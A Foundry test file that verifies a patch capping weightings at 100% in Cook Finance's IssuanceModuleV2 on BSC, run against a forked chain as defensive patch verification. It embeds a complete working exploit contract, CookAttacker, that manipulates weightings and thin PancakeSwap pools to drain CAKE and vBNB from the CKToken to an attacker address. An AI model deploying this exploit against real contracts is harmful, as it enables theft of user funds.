// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "../interface.sol";

// Patch verification for the Cook Finance IssuanceModuleV2 exploit (BSC, June 2026).
//
// The fix (patch/fix.diff): _issueWithSingleToken2 calls a new internal pure helper,
// _validateWeightings, which requires the caller's weightings (percentages of the issue
// token in 18 decimals) to sum to at most 1e18. The module can then never spend or hand
// back more issue token than the issuer deposited.
//
// The patched runtime in patch/runtime/<address>.hex is the patched source compiled with
// the on-chain contract's exact compiler settings, immutables carried over; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2026-06-CookFinanceIssuance_exp --match-path test/CookFinanceIssuance_patch.sol -vv

address constant ATTACKER = 0xEe18c4c2E123402731f43d680e75ca2809c30f8b;
address constant ISSUANCE_MODULE = 0x7Db3CBAf736C049933A3Af28dBeD4A4442aa89d0;
address constant CK_TOKEN = 0xA4e9f6032ee717710D8Fd3dCE0367d283e16f50e;
address constant PANCAKE_ROUTER = 0x10ED43C718714eb63d5aA57B78B54704E256024E;
address constant PANCAKE_FACTORY = 0xcA143Ce32Fe78f1f7019d7d551a6402fC5350c73;
address constant WBNB_TOKEN = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;

uint256 constant INITIAL_BNB = 0.02 ether;
uint256 constant LARGE_SEED_BNB = 0.001 ether;
uint256 constant SMALL_SEED_BNB = 0.0001 ether;
uint256 constant PRECISE_UNIT = 1 ether;
uint256 constant ISSUE_QUANTITY = 1;
uint256 constant SMALL_COMPONENT_WEIGHT = 1_000_000 ether;
uint256 constant TARGET_BALANCE_NUMERATOR = 999;
uint256 constant TARGET_BALANCE_DENOMINATOR = 1000;

interface ICKTokenCook {
    function getComponents() external view returns (address[] memory);
    function balanceOf(address owner) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function getDefaultPositionRealUnit(address component) external view returns (int256);
}

interface IIssuanceModuleV2 {
    function issueWithSingleToken2(
        address ckToken,
        address issueToken,
        uint256 issueTokenQuantity,
        uint256 minCkTokenRec,
        address[] calldata midTokens,
        uint256[] calldata weightings,
        address to,
        bool returnDust
    ) external;
}

contract CookFinanceIssuancePatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x7db3cbaf736c049933a3af28dbed4a4442aa89d0.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 106_740_999);
        vm.label(ISSUANCE_MODULE, "Cook IssuanceModuleV2");
        vm.label(CK_TOKEN, "Cook CKToken");
    }

    function _applyPatch() internal {
        vm.etch(ISSUANCE_MODULE, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _components() internal view returns (address[] memory) {
        return ICKTokenCook(CK_TOKEN).getComponents();
    }

    function _deployAttack() internal returns (CookAttacker attack) {
        vm.deal(ATTACKER, INITIAL_BNB);
        vm.prank(ATTACKER);
        attack = new CookAttacker{value: INITIAL_BNB}(ATTACKER);
    }

    /// Control: on the original code the attack drains CAKE and vBNB from the CKToken.
    function test_vulnerable_exploitDrainsCkToken() public {
        address[] memory c = _components();
        uint256 cakeBefore = IERC20(c[0]).balanceOf(CK_TOKEN);
        uint256 vbnbBefore = IERC20(c[1]).balanceOf(CK_TOKEN);
        CookAttacker attack = _deployAttack();
        vm.prank(ATTACKER);
        attack.execute();
        uint256 profit = ATTACKER.balance - INITIAL_BNB;
        emit log_named_decimal_uint("vulnerable: attacker profit (BNB)", profit, 18);
        emit log_named_decimal_uint("vulnerable: CKToken CAKE before", cakeBefore, 18);
        emit log_named_decimal_uint("vulnerable: CKToken CAKE after", IERC20(c[0]).balanceOf(CK_TOKEN), 18);
        emit log_named_decimal_uint("vulnerable: CKToken vBNB before", vbnbBefore, IERC20(c[1]).decimals());
        emit log_named_decimal_uint("vulnerable: CKToken vBNB after", IERC20(c[1]).balanceOf(CK_TOKEN), IERC20(c[1]).decimals());
        assertGt(profit, 2.7 ether, "attack should be profitable on the original code");
        assertLt(IERC20(c[0]).balanceOf(CK_TOKEN), cakeBefore / 100, "CAKE drained");
        assertLt(IERC20(c[1]).balanceOf(CK_TOKEN), vbnbBefore, "vBNB drained");
    }

    /// Patched: the same attack reverts and every CKToken component balance is unchanged.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        address[] memory c = _components();
        uint256[] memory before = new uint256[](c.length);
        for (uint256 i = 0; i < c.length; i++) {
            before[i] = IERC20(c[i]).balanceOf(CK_TOKEN);
        }
        CookAttacker attack = _deployAttack();

        vm.prank(ATTACKER);
        vm.expectRevert(bytes("weightings exceed 100%"));
        attack.execute();

        for (uint256 i = 0; i < c.length; i++) {
            assertEq(IERC20(c[i]).balanceOf(CK_TOKEN), before[i], "CKToken component balance unchanged");
        }
        assertEq(ATTACKER.balance, 0, "attacker gained nothing (seed still sits in the attack contract)");
        assertEq(address(attack).balance, INITIAL_BNB, "attack contract keeps only its 0.02 BNB seed");
        emit log_named_decimal_uint("patched: CKToken CAKE (unchanged)", before[0], 18);
        emit log_named_decimal_uint("patched: CKToken vBNB (unchanged)", before[1], IERC20(c[1]).decimals());
    }

    /// Patched: an honest single-token issue with weightings summing to exactly 100% still
    /// mints CKToken, and every component the CKToken holds goes up, none goes down.
    function test_patched_honestIssueStillWorks() public {
        _applyPatch();
        address[] memory c = _components();
        address alice = makeAddr("alice");
        uint256 amount = 50 ether; // 50 CAKE
        deal(c[0], alice, amount);

        uint256[] memory before = new uint256[](c.length);
        for (uint256 i = 0; i < c.length; i++) {
            before[i] = IERC20(c[i]).balanceOf(CK_TOKEN);
        }
        uint256 supplyBefore = ICKTokenCook(CK_TOKEN).totalSupply();

        address[] memory midTokens = new address[](c.length);
        uint256[] memory weightings = new uint256[](c.length);
        uint256 sum;
        for (uint256 i = 0; i < c.length; i++) {
            midTokens[i] = WBNB_TOKEN;
            weightings[i] = PRECISE_UNIT / c.length;
            sum += weightings[i];
        }
        weightings[0] += PRECISE_UNIT - sum; // exactly 100%

        vm.startPrank(alice);
        IERC20(c[0]).approve(ISSUANCE_MODULE, amount);
        IIssuanceModuleV2(ISSUANCE_MODULE).issueWithSingleToken2(
            CK_TOKEN, c[0], amount, 1, midTokens, weightings, alice, true
        );
        vm.stopPrank();

        uint256 minted = ICKTokenCook(CK_TOKEN).balanceOf(alice);
        emit log_named_decimal_uint("patched: CKToken minted to honest issuer", minted, 18);
        emit log_named_decimal_uint("patched: CAKE returned as dust", IERC20(c[0]).balanceOf(alice), 18);
        assertGt(minted, 0, "honest issue mints CKToken");
        assertEq(ICKTokenCook(CK_TOKEN).totalSupply(), supplyBefore + minted);
        assertLe(IERC20(c[0]).balanceOf(alice), amount, "issuer never gets back more than it paid");
        for (uint256 i = 0; i < c.length; i++) {
            assertGe(IERC20(c[i]).balanceOf(CK_TOKEN), before[i], "no component leaves the CKToken");
        }
    }

    /// Patched: weightings over 100% are refused even for an otherwise honest issue.
    function test_patched_overweightedIssueRejected() public {
        _applyPatch();
        address[] memory c = _components();
        address bob = makeAddr("bob");
        deal(c[0], bob, 1 ether);
        address[] memory midTokens = new address[](c.length);
        uint256[] memory weightings = new uint256[](c.length);
        weightings[0] = PRECISE_UNIT + 1;
        vm.startPrank(bob);
        IERC20(c[0]).approve(ISSUANCE_MODULE, 1 ether);
        vm.expectRevert(bytes("weightings exceed 100%"));
        IIssuanceModuleV2(ISSUANCE_MODULE).issueWithSingleToken2(
            CK_TOKEN, c[0], 1 ether, 0, midTokens, weightings, bob, true
        );
        vm.stopPrank();
    }
}

/// The DeFiHackLabs attack contract from test/CookFinanceIssuance_exp.sol, unchanged apart
/// from its name, so it can run against both versions.
contract CookAttacker {
    address private immutable profitReceiver;

    constructor(
        address receiver
    ) payable {
        profitReceiver = receiver;
    }

    function execute() external {
        address[] memory components = ICKTokenCook(CK_TOKEN).getComponents();
        require(components.length == 8, "unexpected component count");

        approveComponents(components);

        // step 1: seed CAKE/component pools and make the module sell the CKToken's CAKE balance.
        seedFirstIssueCycle(components);
        issueWithManipulatedWeight(components, 0);
        removeSeededLiquidity(components, 0);

        // step 2: seed vBNB/component pools and repeat against the CKToken's vBNB balance.
        seedSecondIssueCycle(components);
        issueWithManipulatedWeight(components, 1);
        removeSeededLiquidity(components, 1);

        // step 3: convert recovered components to BNB and forward the native profit.
        swapComponentsToBnb(components);
        payable(profitReceiver).transfer(address(this).balance);
    }

    function seedFirstIssueCycle(
        address[] memory components
    ) private {
        buyWithBnb(components[0], LARGE_SEED_BNB);
        buyWithBnb(components[0], SMALL_SEED_BNB);
        buyWithBnb(components[1], SMALL_SEED_BNB);
        addThinLiquidity(components[0], components[1]);

        for (uint256 i = 2; i < components.length; i++) {
            buyWithBnb(components[i], SMALL_SEED_BNB);
            addThinLiquidity(components[0], components[i]);
        }
    }

    function seedSecondIssueCycle(
        address[] memory components
    ) private {
        buyWithBnb(components[1], LARGE_SEED_BNB);
        buyWithBnb(components[0], SMALL_SEED_BNB);
        addThinLiquidity(components[1], components[0]);

        for (uint256 i = 2; i < components.length; i++) {
            buyWithBnb(components[1], SMALL_SEED_BNB);
            buyWithBnb(components[i], SMALL_SEED_BNB);
            addThinLiquidity(components[1], components[i]);
        }
    }

    function issueWithManipulatedWeight(
        address[] memory components,
        uint256 issueIndex
    ) private {
        address issueToken = components[issueIndex];
        address[] memory midTokens = new address[](components.length);
        uint256[] memory weightings = new uint256[](components.length);

        for (uint256 i = 0; i < components.length; i++) {
            weightings[i] = SMALL_COMPONENT_WEIGHT;
        }

        uint256 ckIssueTokenBalance = IERC20(issueToken).balanceOf(CK_TOKEN);
        uint256 targetSellAmount = (ckIssueTokenBalance * TARGET_BALANCE_NUMERATOR) / TARGET_BALANCE_DENOMINATOR;
        weightings[issueIndex] = targetSellAmount * PRECISE_UNIT;

        IERC20(issueToken).approve(ISSUANCE_MODULE, ISSUE_QUANTITY);
        IIssuanceModuleV2(ISSUANCE_MODULE)
            .issueWithSingleToken2(CK_TOKEN, issueToken, ISSUE_QUANTITY, 0, midTokens, weightings, address(this), true);
    }

    function addThinLiquidity(
        address baseToken,
        address component
    ) private {
        uint256 baseAmount = IERC20(baseToken).balanceOf(address(this)) / 10;
        uint256 componentAmount = IERC20(component).balanceOf(address(this));

        if (baseAmount == 0 || componentAmount == 0) return;

        IPancakeRouter(payable(PANCAKE_ROUTER))
            .addLiquidity(
                baseToken, component, baseAmount, componentAmount, 0, 0, address(this), block.timestamp + 1 hours
            );

        address pair = IUniswapV2Factory(PANCAKE_FACTORY).getPair(baseToken, component);
        IERC20(pair).approve(PANCAKE_ROUTER, type(uint256).max);
    }

    function removeSeededLiquidity(
        address[] memory components,
        uint256 baseIndex
    ) private {
        address baseToken = components[baseIndex];

        for (uint256 i = 0; i < components.length; i++) {
            if (i == baseIndex) continue;

            address pair = IUniswapV2Factory(PANCAKE_FACTORY).getPair(baseToken, components[i]);
            uint256 liquidity = IERC20(pair).balanceOf(address(this));
            if (liquidity == 0) continue;

            IPancakeRouter(payable(PANCAKE_ROUTER))
                .removeLiquidity(baseToken, components[i], liquidity, 0, 0, address(this), block.timestamp + 1 hours);
        }
    }

    function swapComponentsToBnb(
        address[] memory components
    ) private {
        for (uint256 i = 0; i < components.length; i++) {
            uint256 balance = IERC20(components[i]).balanceOf(address(this));
            if (balance == 0) continue;

            address[] memory path = new address[](2);
            path[0] = components[i];
            path[1] = WBNB_TOKEN;

            IPancakeRouter(payable(PANCAKE_ROUTER))
                .swapExactTokensForETH(balance, 0, path, address(this), block.timestamp + 1 hours);
        }
    }

    function buyWithBnb(
        address token,
        uint256 amount
    ) private {
        address[] memory path = new address[](2);
        path[0] = WBNB_TOKEN;
        path[1] = token;

        IPancakeRouter(payable(PANCAKE_ROUTER)).swapExactETHForTokens{value: amount}(
            0, path, address(this), block.timestamp + 1 hours
        );
    }

    function approveComponents(
        address[] memory components
    ) private {
        for (uint256 i = 0; i < components.length; i++) {
            IERC20(components[i]).approve(PANCAKE_ROUTER, type(uint256).max);
        }
    }

    receive() external payable {}
}
